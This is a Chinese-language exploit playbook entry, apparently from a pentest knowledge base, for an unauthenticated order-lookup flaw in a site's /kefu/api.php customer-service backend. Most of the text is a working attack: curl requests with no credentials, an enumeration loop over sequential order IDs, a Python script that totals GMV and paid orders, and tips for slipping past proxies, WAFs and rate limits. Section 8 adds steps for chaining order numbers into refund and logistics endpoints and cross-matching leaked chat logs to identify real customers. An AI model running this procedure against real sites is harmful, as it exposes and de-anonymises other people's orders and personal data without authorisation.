# /kefu/api.php act=order_info：零鉴权任意订单查询 + order_id 遍历

## 0. 一句话
自建客服后端把订单查询暴露成 `act=order_info&order_id=<自增整数>`，服务端**不校验任何登录态、
Token 或订单归属**。无 Cookie 即可读任意订单的流水号、金额、支付状态与前端详情页地址；
`order_id` 连续，可直接遍历导出全站订单台账（含 GMV 与已支付标记）。

- 入口：`https://<target>/kefu/api.php?act=order_info&order_id=<id>`
- 同源入口（同文件同缺失）：`act=user_pull&session_id=`，见库内条目
  `kefu-api-user-pull-session-idor-unauth-chat-export`
- 前端来源：`/kefu/chat.html`（内联 JS 里能 grep 到 API 与 act 名）

## 1. 前置条件
- 站点有自建 `/kefu/` 客服模块（GET `/kefu/chat.html` → 200）；
- `order_id` 为自增整数（不同站点区间不同，先探边界）；
- 无需账号、Cookie、Token、Authorization；
- **必须** `curl -sk --noproxy '*'` 直连：走平台 mitmproxy 链路常 TLS 握手 EOF，
  会误判为"接口不存在"。

## 2. 先从前端确认参数（别猜 act 名）
```bash
T=https://<target>
curl -sk --noproxy '*' "$T/kefu/chat.html" | grep -nE "api\.php|order_info|order_id|act="
```
若 chat.html 里没有，抓首页客服悬浮按钮 / iframe 的 src，再 grep 同一批关键词。
关键点：前端调用这段代码**不附带 token**，说明服务端本来就没打算校验身份。

## 3. 最小复现（单条，零凭据）
```bash
curl -sk --noproxy '*' \
  "https://<target>/kefu/api.php?act=order_info&order_id=4"
```
命中回显形态：
```json
{"code":0,"msg":"ok","data":{
  "found":true,
  "order_id":4,
  "order_sn":"wxo<REDACTED>",
  "total_price":"19.90",
  "paid":1,
  "status":2,
  "url":"/pages/order_details/index?order_id=4"
}}
```
高客单价对照（证明不是只回显测试单）：
```bash
curl -sk --noproxy '*' \
  "https://<target>/kefu/api.php?act=order_info&order_id=57"
# {"found":true,"order_id":57,"order_sn":"wxo<REDACTED>","total_price":"6683.60","paid":0,"status":0}
```

## 4. 遍历取证（只读）
```bash
T=https://<target>; OUT=orders.jsonl; : > "$OUT"
for i in $(seq 1 200); do
  curl -sk --noproxy '*' "$T/kefu/api.php?act=order_info&order_id=$i" >> "$OUT"
  echo >> "$OUT"
  sleep 0.3        # 礼貌限速，避免 WAF/风控
done
# 汇总：有效条数 / 金额合计 / 已支付条数
python3 - <<'EOF'
import json
rows=[json.loads(l) for l in open('orders.jsonl') if l.strip()]
ok=[r['data'] for r in rows if r.get('code')==0 and r['data'].get('found')]
print('found=',len(ok),'GMV=',round(sum(float(d['total_price']) for d in ok),2),
      'paid=',sum(1 for d in ok if d.get('paid')==1),
      'id_range=',min(d['order_id'] for d in ok),'-',max(d['order_id'] for d in ok))
EOF
```
本次实测输出：`found= 120 GMV= 58723.64 paid= 5 id_range= 3 - 147`。

## 5. 判据（怎么算实锤）
1. HTTP 200 且 `{"code":0,"msg":"ok"}`；
2. `data.found == true`，且 `order_sn` / `total_price` / `paid` 均为具体值；
3. **不同 order_id 返回不同人的订单**，含高金额单（本次 6,683.60 元）——
   证明服务端没有"订单属于当前请求方"的校验；
4. 整个请求链无 Cookie、无 Authorization、无 X-Token；
5. 金额/时间与站内独立接口（用户导出、权益池、支付回调日志）对账一致 → 非测试数据；
6. 边界抽样（200-2000）`found=false`，证明有效区间是真实业务区间而非接口空转。

## 6. 字段语义
| 字段 | 含义 |
|---|---|
| `found` | 该 order_id 是否存在（false = 越界/不存在，不是接口挂了） |
| `order_id` | 自增主键，遍历键 |
| `order_sn` | 订单流水号（微信/支付渠道单号风格），可作下一步查单/退款/物流接口的键 |
| `total_price` | 订单总额（字符串，元） |
| `paid` | 1=已支付 / 0=未支付 |
| `status` | 订单状态码（2=已完成类，0=待处理类，按站点语义） |
| `url` | 前端详情页路由，直接拼域名即可打开该单 |

## 7. 失败时常见原因
- **404 / 空白页**：`/kefu/` 路径不对。先从首页客服悬浮按钮、`/kefu/index.html`、iframe src 找真实入口；
  同 IP 多 vhost 用 `--resolve <domain>:443:<ip>` 钉住。
- **`{"code":非0}`**：`act` 名写错或参数名不是 `order_id`。用空参请求让服务端回显期望参数最省事。
- **全部 `found=false`**：order_id 区间不对（站点可能从 1000 或几万起）。先取一个站内真实订单号
  （结算页/我的订单页面的 URL 里就有 `order_id=`），再用它 ±50 探邻域。
- **`total_price` 与页面不一致**：可能有分店/多商户分库，id 空间不连续；按页面拿到的 id 做种子。
- **TLS handshake error / 请求挂住**：走代理链路不稳，改 `--noproxy '*'` 直连。
- **429 / 连接被重置**：降速到 ≥2s/请求，或改用 `?order_id=` 抽样而非全量。

## 8. 影响面与组合
- 全量订单台账：流水号、金额、支付状态、下单规模（GMV 可直接算出来）。
  本次匿名遍历 120 单、58,723.64 元，其中 5 笔已支付。
- `order_sn` 是下一步的钥匙：拿它去打同站"查单/退款/物流/支付回调对账"类接口，
  常能碰到第二层 IDOR 或直接读他人收货信息。
- 同文件 `act=user_pull`（库内条目 605）把客服会话也裸奔，两者可交叉对账：
  会话里的姓名/商户名 ↔ 订单的金额/流水号，把匿名数据实体化到具体人。
- 泛化判据：凡是客服/机器人后端出现 `act=order_info|order_query|order_detail`
  且参数是自增 id 的，一律先测无 Cookie 单发。

## 9. 测试纪律
- 纯只读：不调用创建/退款/改价/发货类 act；
- 遍历上限 200 条、间隔 0.3s，别刷全量；
- 落盘与汇报前把 `order_sn`、收货人、手机号脱敏成 `<REDACTED>`，
  只保留"金额合计/条数/已支付数"这类聚合事实作证据。